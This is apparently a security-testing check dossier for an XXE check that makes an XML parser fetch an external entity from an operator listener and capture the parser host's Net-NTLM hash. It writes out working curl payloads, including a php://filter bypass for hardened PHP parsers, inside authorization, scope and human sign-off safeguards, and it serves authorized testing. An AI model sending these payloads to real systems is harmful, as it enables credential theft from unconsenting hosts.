MANUAL VERIFICATION REQUIRED — DO NOT AUTO-RUN

# Check dossier — `xxe-entity-ntlm-relay`

Classification: **critical**
Reason: the confirming step relays a captured Net-NTLM credential into an
internal SMB service — an authentication attempt against a second system that
can create a session or lock an account.

Category: INPVAL
Draft/YAML: not authored; recorded as a branch of the `xxe_entity_expansion`
tree (same entry and step, different consequence) in
`Agent Talk/12-01-2026/xuanwu-ledger.md`.
Scope line: an isolated lab XML endpoint plus one SMB listener the operator
owns, on a network where both the XML parser host and the SMB service are inside
the authorized scope.

## 1. What would be sent

Two hosts: `LISTENER` (operator-owned HTTP + SMB, e.g. an isolated lab VM) and
`TARGET` (the XML endpoint). `TOKEN` is a per-run random marker.

```bash
# 1. the XML body: external entity pointing at the operator listener
curl -i -sS -X POST '<TARGET>/<XML_ROUTE>' \
  -H 'Content-Type: application/xml' \
  --data '<?xml version="1.0"?>
<!DOCTYPE r [<!ENTITY x SYSTEM "http://<LISTENER>/<TOKEN>">]>
<r>&x;</r>'

# 2. watch the listener: HTTP hit first, then the NTLM negotiation
#    (tcpdump / the lab SMB service log; do not relay automatically)
```

Variants:

1. `http-entity` — external entity over HTTP, listener answers `401 NTLM`.
2. `https-entity` — same over HTTPS with a listener certificate the parser
   trusts (only where the lab uses a private CA).

### Variant for hardened PHP (parameter entity + `php://filter`)

When the endpoint calls `DOMDocument::loadXML()` without `LIBXML_NOENT`, the
classic `<!ENTITY x SYSTEM ...>` never fires. Two documented bypasses apply
(PT SWARM, "Impossible XXE in PHP"):

```bash
curl -i -sS -X POST '<TARGET>/<XML_ROUTE>' \
  -H 'Content-Type: application/xml' \
  --data '<?xml version="1.0"?>
<!DOCTYPE x SYSTEM "php://filter/resource=http://<LISTENER>/<TOKEN>">
<x></x>'
```

- The **parameter entity** path is processed while the DTD loads, before the
  application's own `nodeType` check runs.
- `php://filter/resource=` is a PHP stream wrapper, so `LIBXML_NONET` (which
  blocks `http://` at the libxml layer) does not apply; the wrapper performs
  the fetch.
- This variant proves **entity resolution only**. It is not the NTLM branch:
  to reach that, the listener must answer `401 NTLM` as described above.
- Classic payloads fail for two separate reasons — no `LIBXML_NOENT`/`DTDVALID`
  (no nested entity expansion) and no `LIBXML_DTDLOAD` (DTD not loaded) — so a
  negative result on the classic payload says nothing about this one.

## 2. Expected result if the target is weak

- The listener logs a request for `/<TOKEN>` from the parser host — proof the
  external entity was resolved.
- The parser then answers the `401 NTLM` challenge: a `NTLMSSP` `AUTHENTICATE`
  message arrives at the listener carrying the parser account's Net-NTLM hash.
- Only that second message is the branch's signal: `entity-expanded` alone is
  the existing file-read tree and does not prove credential material left the
  host.

## 3. Distinguishing a false positive

- A callback from the operator's own browser, a proxy, or a WAF prefetcher is
  not the parser. Correlate the source address with the target host.
- An HTTP hit with no NTLM negotiation means the client did not attempt
  integrated authentication (non-Windows parser, or `HttpURLConnection` with
  authentication disabled) — entity resolution only, not this branch.
- A listener that answers `200` never triggers the credential exchange; the
  `401` challenge is part of the test, not an error.
- A cached DTD or a shared egress proxy can produce the first hit; repeat with
  a fresh `TOKEN` once.

## 4. Limits and warnings

- Side effects: the parser may cache the DTD and the SMB account may be locked
  by repeated authentication failures. One relay attempt per account, never a
  loop.
- Never relay to a production SMB service. Use an isolated lab SMB listener and
  a disposable parser account.
- This dossier stops at *capturing* the negotiation. Relaying it to a third
  system is a separate, explicitly authorized engagement step.
- Request budget: 2 XML posts, 1 listener correlation; no retries beyond that.
- Adding a callback oracle kind to `ORACLE_KINDS` is a separate approved change;
  nothing in the tree set executes this branch today.

## 5. Raw evidence to keep

- The XML body as sent (redact the listener host if required).
- Listener log lines: method, path with `TOKEN`, source address, timestamp.
- The `NTLMSSP` message type sequence, with the hash material redacted.
- Target, authorization reference, and the statement that no relay followed.

## 6. Reviewer sign-off (human)

- [ ] Both hosts are inside the authorized scope.
- [ ] The listener is operator-owned and isolated; no third-party SMB target.
- [ ] The credential is captured, not relayed, in this run.
- [ ] Account-lockout risk is accepted for a disposable parser account.
- [ ] No auto-run path exists for this branch in code or UI.

Operator notes:

```
<free text>
```
